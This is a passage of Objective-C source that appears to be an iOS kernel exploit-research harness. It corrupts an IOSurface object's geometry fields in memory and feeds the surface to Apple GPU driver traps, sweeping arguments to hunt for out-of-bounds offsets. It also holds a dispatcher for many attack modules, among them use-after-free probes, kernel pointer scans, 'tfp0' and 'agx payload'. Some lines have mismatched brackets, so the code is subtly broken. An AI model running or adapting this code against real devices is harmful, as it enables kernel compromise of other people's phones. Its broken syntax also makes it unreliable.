    t[0xa8 / 8] = evilBpr;
    t[0x90 / 8] = evilAlloc;
    [out appendFormat:@"after overwrite: w=%lu h=%lu bpr=%zu alloc=%zu\n",
     (unsigned long)IOSurfaceGetWidth(surf),
     (unsigned long)IOSurfaceGetHeight(surf),
     IOSurfaceGetBytesPerRow(surf), IOSurfaceGetAllocSize(surf)];

    // ---- open the GPU and hand it the surface ID ----
    typedef kern_return_t (*Trap2Fn)(io_connect_t, uint32_t, uintptr_t, uintptr_t);
    typedef kern_return_t (*TrapN)(io_connect_t, uint32_t, uintptr_t, uintptr_t,
                                   uintptr_t, uintptr_t, uintptr_t, uintptr_t);
    Trap2Fn t2 = (Trap2Fn)dlsym(RTLD_DEFAULT, "IOConnectTrap2");
    TrapN t4 = (TrapN)dlsym(RTLD_DEFAULT, "IOConnectTrap4");
    if (!t2 || !t4) { [out appendString:@"trap entry points ABSENT\n"]; CFRelease(surf); return out; }

    io_connect_t c = 0;
    int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
    if (r != 0 || !c) {
        [out appendFormat:@"AGX not openable (kr=%#x)\n", r];
        // restore and leave
        t[0x98 / 8] = 64; t[0xa0 / 8] = 64; t[0xa8 / 8] = 256; t[0x90 / 8] = 16384;
        CFRelease(surf); return out;
    }

    // the selectors that parse on this path, plus the accepting ones
    const uint32_t sels[] = {4, 5, 6, 13, 14, 15, 16, 17, 18, 19, 20};
    const int NS = (int)(sizeof sels / sizeof sels[0]);
    int calls = 0, nonTrivial = 0;

    for (int si = 0; si < NS; si++) {
        uint32_t sel = sels[si];
        // arity 2: the surface ID in arg1, then in arg2
        for (int which = 1; which <= 2; which++) {
            AveLog([NSString stringWithFormat:@"    iosr->agx: sel=%u arity2 arg%d "
                   @"= surfID %u", sel, which, surfID]);
            kern_return_t kr = (which == 1)
                ? t2(c, sel, (uintptr_t)surfID, 0)
                : t2(c, sel, 0, (uintptr_t)surfID);
            calls++;
            if (kr != 0 && kr != (kern_return_t)0xe00002c2) nonTrivial++;
            [out appendFormat:@"  sel=%u arity2 arg%d=surfID -> %#x\n", sel, which, kr];
        }
        // arity 4: the surface ID in arg0 with the sub-operation selected
        {
            AveLog([NSString stringWithFormat:@"    iosr->agx: sel=%u arity4 "
                   @"arg0=surfID arg3=2", sel]);
            kern_return_t kr = t4(c, sel, (uintptr_t)surfID, 64, 0, 2, 0, 0);
            calls++;
            if (kr != 0 && kr != (kern_return_t)0xe00002c2) nonTrivial++;
            [out appendFormat:@"  sel=%u arity4 arg0=surfID arg3=2 -> %#x\n", sel, kr];
        }
        // and with the corrupted size in arg1, which is the size parameter
        {
            AveLog([NSString stringWithFormat:@"    iosr->agx: sel=%u arity4 "
                   @"arg0=surfID arg1=%llu arg3=2", sel,
                   (unsigned long long)evilBpr]);
            kern_return_t kr = t4(c, sel, (uintptr_t)surfID,
                                  (uintptr_t)evilBpr, 0, 2, 0, 0);
            calls++;
            if (kr != 0 && kr != (kern_return_t)0xe00002c2) nonTrivial++;
            [out appendFormat:@"  sel=%u arity4 arg0=surfID arg1=%llu arg3=2 -> %#x\n",
             sel, (unsigned long long)evilBpr, kr];
        }
    }
    IOServiceClose(c);

    // ---- restore the geometry, so nothing is left corrupted ----
    t[0x98 / 8] = 64; t[0xa0 / 8] = 64; t[0xa8 / 8] = 256; t[0x90 / 8] = 16384;
    [out appendFormat:@"restored: w=%lu h=%lu bpr=%zu alloc=%zu\n",
     (unsigned long)IOSurfaceGetWidth(surf),
     (unsigned long)IOSurfaceGetHeight(surf),
     IOSurfaceGetBytesPerRow(surf), IOSurfaceGetAllocSize(surf)];
    CFRelease(surf);

    [out appendFormat:@"iosurface->AGX done: %d calls, %d non-trivial answers\n",
     calls, nonTrivial];
    return out;
}

// ---- with the surface ID selecting the sub-operation, sweep the rest ---------
// The iosurface->AGX bridge found something no sweep had produced: handing AGX
// sel=4 the IOSurface ID in arg2 returns the SAME driver-specific status 0xe that
// arg=2 returns.  So the argument this selector reads is a surface handle, and a
// real surface selects the same sub-operation as the magic value 2.
//
// That matters because the surface's geometry is ours to set.  The bridge
// corrupted a 64x64 surface to w=65536 h=65536 bpr=262144 and the IOSurface API
// reported exactly those values, so the kernel reads dimensions from a struct in
// our heap.  A driver that computes an offset from width or bytesPerRow will
// compute it from our number.
//
// The size parameter is capped at 256, so the length of any write is bounded -
// but the OFFSET need not be, and the offset is what a corrupted width produces.
// This holds the surface ID fixed in the position that selects the
// sub-operation and sweeps every other argument across a wide range, looking for
// one whose answer tracks it.
NSString *ModIOSRParams(void) {
    NSMutableString *out = [NSMutableString string];
    NSArray *paths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                         NSUserDomainMask, YES);
    NSString *logf = [[paths firstObject]
                      stringByAppendingPathComponent:@"iosr_params.txt"];
    NSMutableString *buf = [NSMutableString string];

    // ---- a surface with geometry we control ----
    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(64), (id)kIOSurfaceHeight: @(64),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) { [out appendString:@"IOSurfaceCreate failed\n"]; return out; }
    uint64_t obj = (uint64_t)surf;
    uint64_t inner = *(uint64_t *)(obj + 0x08);
    if (inner < 0x100000000ULL || inner > 0x7f0000000000ULL) {
        [out appendFormat:@"bad inner pointer %#llx\n",
         (unsigned long long)inner];
        CFRelease(surf); return out;
    }
    uint64_t *t = (uint64_t *)inner;
    if (t[0x28 / 8] != 0x4d55545aULL || t[0x60 / 8] != 0x4d55545a4d55545aULL) {
        [out appendString:@"magic mismatch\n"]; CFRelease(surf); return out;
    }
    uint32_t surfID = IOSurfaceGetID(surf);

    // the geometry values to try: real, mildly corrupted, and far corrupted
    struct { uint64_t w, h, bpr, alloc; const char *tag; } geos[] = {
        {64, 64, 256, 16384, "real"},
        {256, 256, 1024, 262144, "mild"},
        {4096, 4096, 16384, 16777216, "far"},
        {65536, 65536, 262144, 1073741824, "extreme"},
    };
    const int NG = 4;

    typedef kern_return_t (*Trap2Fn)(io_connect_t, uint32_t, uintptr_t, uintptr_t);
    typedef kern_return_t (*TrapN)(io_connect_t, uint32_t, uintptr_t, uintptr_t,
                                   uintptr_t, uintptr_t, uintptr_t, uintptr_t);
    Trap2Fn t2 = (Trap2Fn)dlsym(RTLD_DEFAULT, "IOConnectTrap2");
    TrapN t4 = (TrapN)dlsym(RTLD_DEFAULT, "IOConnectTrap4");
    TrapN t6 = (TrapN)dlsym(RTLD_DEFAULT, "IOConnectTrap6");
    if (!t2 || !t4 || !t6) { [out appendString:@"trap ABSENT\n"]; CFRelease(surf); return out; }

    io_connect_t c = 0;
    int r = openUserClient("AGXAcceleratorG13P_B0", 1, &c);
    if (r != 0 || !c) {
        [out appendFormat:@"AGX not openable (kr=%#x)\n", r];
        CFRelease(surf); return out;
    }

    // values to sweep: small, the size range, and far beyond it
    const uint64_t vals[] = {
        0, 1, 2, 3, 4, 8, 16, 32, 64, 128, 255, 256, 257, 512, 1024, 4096,
        16384, 65536, 262144, 0x1000000, 0x7fffffff, 0x80000000,
        0xffffffffffffffffULL
    };
    const int NV = (int)(sizeof vals / sizeof vals[0]);

    int changed = 0, calls = 0;
    const uint32_t sels[] = {4, 5, 6};
    const int NS = 3;

    for (int g = 0; g < NG; g++) {
        // set the geometry
        t[0x98 / 8] = geos[g].w;
        t[0xa0 / 8] = geos[g].h;
        t[0xa8 / 8] = geos[g].bpr;
        t[0x90 / 8] = geos[g].alloc;
        [buf appendFormat:@"\n==== geometry %s: w=%llu h=%llu bpr=%llu "
                    @"alloc=%llu (API: w=%lu bpr=%zu) ====\n",
         geos[g].tag, (unsigned long long)geos[g].w,
         (unsigned long long)geos[g].h, (unsigned long long)geos[g].bpr,
         (unsigned long long)geos[g].alloc,
         (unsigned long)IOSurfaceGetWidth(surf),
         IOSurfaceGetBytesPerRow(surf)];

        for (int si = 0; si < NS; si++) {
            uint32_t sel = sels[si];
            // arity 2: arg2 = surfID (the sub-operation), arg1 swept
            {
                kern_return_t prev = 0;
                int first = 1;
                for (int vi = 0; vi < NV; vi++) {
                    kern_return_t kr = t2(c, sel, (uintptr_t)vals[vi],
                                          (uintptr_t)surfID);
                    calls++;
                    if (first) { prev = kr; first = 0; }
                    else if (kr != prev) {
                        changed++;
                        [buf appendFormat:@"  %s sel=%u t2 arg1=%llu arg2=surfID "
                                    @"-> %#x (was %#x)\n", geos[g].tag, sel,
                         (unsigned long long)vals[vi], kr, prev];
                        prev = kr;
                    }
                }
            }
            // arity 4: arg0 = surfID, arg1 and arg2 and arg3 swept in turn
            for (int ai = 1; ai <= 3; ai++) {
                kern_return_t prev = 0;
                int first = 1;
                for (int vi = 0; vi < NV; vi++) {
                    uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
                    a[0] = (uintptr_t)surfID;
                    a[ai] = (uintptr_t)vals[vi];
                    kern_return_t kr = t4(c, sel, a[0], a[1], a[2], a[3],
                                          a[4], a[5]);
                    calls++;
                    if (first) { prev = kr; first = 0; }
                    else if (kr != prev) {
                        changed++;
                        [buf appendFormat:@"  %s sel=%u t4 arg%d=%llu arg0=surfID "
                                    @"-> %#x (was %#x)\n", geos[g].tag, sel, ai,
                         (unsigned long long)vals[vi], kr, prev];
                        prev = kr;
                    }
                }
            }
            // arity 6: arg0 = surfID, arg1..arg5 swept in turn
            for (int ai = 1; ai <= 5; ai++) {
                kern_return_t prev = 0;
                int first = 1;
                for (int vi = 0; vi < NV; vi++) {
                    uintptr_t a[6] = {0, 0, 0, 0, 0, 0};
                    a[0] = (uintptr_t)surfID;
                    a[ai] = (uintptr_t)vals[vi];
                    kern_return_t kr = t6(c, sel, a[0], a[1], a[2], a[3],
                                          a[4], a[5]);
                    calls++;
                    if (first) { prev = kr; first = 0; }
                    else if (kr != prev) {
                        changed++;
                        [buf appendFormat:@"  %s sel=%u t6 arg%d=%llu arg0=surfID "
                                    @"-> %#x (was %#x)\n", geos[g].tag, sel, ai,
                         (unsigned long long)vals[vi], kr, prev];
                        prev = kr;
                    }
                }
            }
        }
    }

    // restore the real geometry, so nothing is left corrupted
    t[0x98 / 8] = 64; t[0xa0 / 8] = 64; t[0xa8 / 8] = 256; t[0x90 / 8] = 16384;
    IOServiceClose(c);
    CFRelease(surf);

    [buf appendFormat:@"\ntotal: %d calls, %d code changes\n", calls, changed];
    [buf writeToFile:logf atomically:YES encoding:NSUTF8StringEncoding error:nil];
    [out appendFormat:@"iosr params done: %d calls, %d changed, written to %@\n",
     calls, changed, logf];
    for (NSString *line in [buf componentsSeparatedByString:@"\n"]) {
        if ([line hasPrefix:@"  "] || [line hasPrefix:@"====")
            || [line hasPrefix:@"total:"])
            [out appendFormat:@"%@\n", line];
    }
    return out;
}

NSString *ModIOTimeSyncReach(void) {
    CFMutableDictionaryRef m = IOServiceMatching("IOTimeSyncClockManager"];
    io_service_t d = m ? IOServiceGetMatchingService(kIOMainPortDefault, m) : 0;   /* consumes m */
    if (!d) {
        m = IOServiceMatching("IOTimeSyncFamily");
        d = m ? IOServiceGetMatchingService(kIOMainPortDefault, m) : 0;            /* consumes m */
    }
    BOOL present = (d != 0);
    if (d) IOObjectRelease(d);
    if (!present)
        return @"IOTimeSyncFamily: service not found (the public panic PoC needs it)";
    // deliberately NOT opened: the race is a 100% reproducible kernel panic.
    return @"IOTimeSyncFamily: service PRESENT - never opened (the race is a "
           @"guaranteed panic: FAR=0xF0, x25=5/6)";
}

// ---------------------------------------------------------------------------
NSString *RunKernelPath(NSString *name) {
    if ([name hasPrefix:@"AppleJPEGDriver"])        return ModAppleJPEGDriver();
    if ([name hasPrefix:@"AppleM2ScalerCSCDriver"]) return ModAppleM2ScalerCSC();
    if ([name hasPrefix:@"AppleKeyStore"])          return ModAppleKeyStore();
    if ([name hasPrefix:@"IOTimeSync"])             return ModIOTimeSyncReach();
    if ([name hasPrefix:@"kernel selector"])        return ModKernelSelectorSweep();
    if ([name hasPrefix:@"openable sweep"])         return ModOpenableSelectorSweep();
    if ([name hasPrefix:@"keystore drive"])       return ModKeyStoreDrive();
    if ([name hasPrefix:@"scaler types"])         return ModM2ScalerTypes();
    if ([name hasPrefix:@"scaler drive"])         return ModScalerDrive();
    if ([name hasPrefix:@"scaler layout"])        return ModScalerLayout();
    if ([name hasPrefix:@"size mismatch"])        return ModSizeMismatch();
    if ([name hasPrefix:@"plane enum"])           return ModPlaneEnum();
    // ORDER MATTERS: these longer prefixes must be tested BEFORE the shorter
    // "real surface", otherwise "real surface types" is swallowed by the
    // combined ModRealSurfaceDrive module (which hangs) and the type sweep
    // never runs at all.
    if ([name hasPrefix:@"real surface types"])     return ModRealSurfaceTypes();
    if ([name hasPrefix:@"real surface"])         return ModRealSurfaceDrive();
    if ([name hasPrefix:@"surface iocore"])       return ModSurfaceIOCore();
    if ([name hasPrefix:@"surface agx"])          return ModSurfaceAGX();
    if ([name hasPrefix:@"surface ane"])          return ModSurfaceANE();
    if ([name hasPrefix:@"ane drive"])             return ModANEDrive();
    if ([name hasPrefix:@"write hunt"])           return ModWriteHunt();
    if ([name hasPrefix:@"size threshold"])        return ModSizeThreshold();
    if ([name hasPrefix:@"field probe"])          return ModFieldProbe();
    if ([name hasPrefix:@"jpeg geometry"])        return ModJPEGGeom();
    if ([name hasPrefix:@"aks oob"])             return ModAKSOOBProbe();
    if ([name hasPrefix:@"aks captured"])        return ModAKSOOBCaptured();
    if ([name hasPrefix:@"aks handle capture"])  return ModAKSHandleCapture();
    if ([name hasPrefix:@"jpeg abi"])            return ModJPEGABI();
    // ORDER MATTERS: the longer prefixes must be tested BEFORE the shorter ones,
    // or "jpeg uaf" swallows "jpeg uaf2" and the wrong module runs.  This is the
    // third prefix collision of the same kind found in this dispatcher.
    if ([name hasPrefix:@"jpeg uaf2"])          return ModJPEGUAF2();
    if ([name hasPrefix:@"jpeg uaf3"])          return ModJPEGUAF3();
    if ([name hasPrefix:@"jpeg uaf4"])          return ModJPEGUAF4();
    if ([name hasPrefix:@"jpeg uaf5"])          return ModJPEGUAF5();
    if ([name hasPrefix:@"scaler uaf"])        return ModScalerUAF();
    if ([name hasPrefix:@"scaler op"])         return ModScalerOpProbe();
    if ([name hasPrefix:@"camera prime"])       return ModJPEGCameraPrime();
    if ([name hasPrefix:@"jpeg uaf6"])          return ModJPEGUAF6();
    if ([name hasPrefix:@"trap probe"])         return ModTrapProbe();
    if ([name hasPrefix:@"surface trap"])       return ModSurfaceTrap();
    if ([name hasPrefix:@"gpu uaf"])            return ModGPUUAF();
    if ([name hasPrefix:@"gpu conn"])           return ModGPUConnFind();
    if ([name hasPrefix:@"agx trap"])           return ModAGXTrap();
    if ([name hasPrefix:@"selector fuzz"])      return ModSelectorFuzz();
    if ([name hasPrefix:@"agx sel4"])           return ModAGXSel4();
    if ([name hasPrefix:@"agx boundary"])       return ModAGXBoundary();
    if ([name hasPrefix:@"agx offbyone"])       return ModAGXOffByOne();
    if ([name hasPrefix:@"kptr scan"])         return ModKptrScan();
    if ([name hasPrefix:@"kptr table"])        return ModKptrTable();
    if ([name hasPrefix:@"kptr verify"])       return ModKptrVerify();
    if ([name hasPrefix:@"kptr source"])       return ModKptrSource();
    if ([name hasPrefix:@"iosurf corrupt"])     return ModIOSurfaceCorrupt();
    if ([name hasPrefix:@"iosurf layout"])      return ModIOSurfaceLayout();
    if ([name hasPrefix:@"gate probe"])         return ModGateProbe();
    if ([name hasPrefix:@"iosurf inner"])      return ModIOSurfaceInner();
    if ([name hasPrefix:@"iosurf reflect"])    return ModIOSurfaceReflect();
    if ([name hasPrefix:@"iosurf kptr"])       return ModIOSurfaceKptr();
    if ([name hasPrefix:@"iosurf race"])       return ModIOSurfaceRace();
    if ([name hasPrefix:@"iosurf remap"])      return ModIOSurfaceRemap();
    if ([name hasPrefix:@"conn race"])         return ModConnRace();
    if ([name hasPrefix:@"post close"])        return ModPostClose();
    if ([name hasPrefix:@"jpeg live"])         return ModJPEGLiveSel();
    if ([name hasPrefix:@"volume fuzz"])       return ModVolumeFuzz();
    if ([name hasPrefix:@"jpeg threshold"])    return ModJPEGThreshold();
    if ([name hasPrefix:@"pdf rights"])         return ModPDFRights();
    if ([name hasPrefix:@"kernel inventory"])  return ModKernelInventory();
    if ([name hasPrefix:@"iokit symbols"])     return ModIOKitSymbols();
    if ([name hasPrefix:@"trap sweep"])         return ModTrapSweep();
    if ([name hasPrefix:@"length probe"])       return ModLengthProbe();
    if ([name hasPrefix:@"selector seq"])       return ModSelectorSeq();
    if ([name hasPrefix:@"memory map"])         return ModMemMap();
    if ([name hasPrefix:@"selector then map"]) return ModSeqMap();
    if ([name hasPrefix:@"all types"])          return ModAllTypes();
    if ([name hasPrefix:@"high types"])         return ModHighTypes();
    if ([name hasPrefix:@"close load"])         return ModCloseLoad();
    if ([name hasPrefix:@"toctou"])             return ModTOCTOU();
    if ([name hasPrefix:@"keystore high"])      return ModKeyStoreHigh();
    if ([name hasPrefix:@"keystore shape"])     return ModKeyStoreShape();
    if ([name hasPrefix:@"keystore scalar"])    return ModKeyStoreScalar();
    if ([name hasPrefix:@"keystore seq"])       return ModKeyStoreSeq();
    if ([name hasPrefix:@"length big"])        return ModLengthBig();
    if ([name hasPrefix:@"output size"])       return ModOutputSize();
    if ([name hasPrefix:@"output threshold"])  return ModOutputThreshold();
    if ([name hasPrefix:@"output content"])    return ModOutputContent();
    if ([name hasPrefix:@"boundary content"])  return ModBoundaryContent();
    if ([name hasPrefix:@"agx parity"])         return ModAGXParity();
    if ([name hasPrefix:@"all words"])          return ModAllWords();
    if ([name hasPrefix:@"bit 11"])            return ModBit11();
    if ([name hasPrefix:@"big words"])          return ModBigWords();
    if ([name hasPrefix:@"tfp0 kernel"])        return ModTFP0();
    if ([name hasPrefix:@"mig sweep"])          return ModMIGSweep();
    if ([name hasPrefix:@"agx payload"])        return ModAGXPayload();
    if ([name hasPrefix:@"agx scalar"])         return ModAGXScalar();
    if ([name hasPrefix:@"trap drive"])         return ModTrapDrive();
    if ([name hasPrefix:@"trap arity"])         return ModTrapArity();
    if ([name hasPrefix:@"trap params"])        return ModTrapParams();
    if ([name hasPrefix:@"trap fine"])          return ModTrapFine();
    if ([name hasPrefix:@"trap addr"])          return ModTrapAddr();
    if ([name hasPrefix:@"trap seq"])           return ModTrapSeq();
    if ([name hasPrefix:@"trap all"])           return ModTrapAll();
    if ([name hasPrefix:@"iosr trap"])          return ModIOSRTrap();
    if ([name hasPrefix:@"iosurface to agx"])  return ModIOSRtoAGX();
    if ([name hasPrefix:@"iosr params"])        return ModIOSRParams();

    if ([name hasPrefix:@"async table"])       return ModAsyncTable();
    if ([name hasPrefix:@"igmp uaf"])          return ModIGMPUAF();
    if ([name hasPrefix:@"vm copy"])           return ModVmCopyProbe();
    if ([name hasPrefix:@"agx index"])         return ModAGXIndexSweep();
    if ([name hasPrefix:@"jpeg uaf"])           return ModJPEGUAF();
    if ([name hasPrefix:@"jpeg sync"])          return ModJPEGSyncProbe();
    if ([name hasPrefix:@"jpeg stall"])         return ModJPEGStallHunt();
    if ([name hasPrefix:@"app group"])              return ModAppGroupDiag();
    return nil;
}
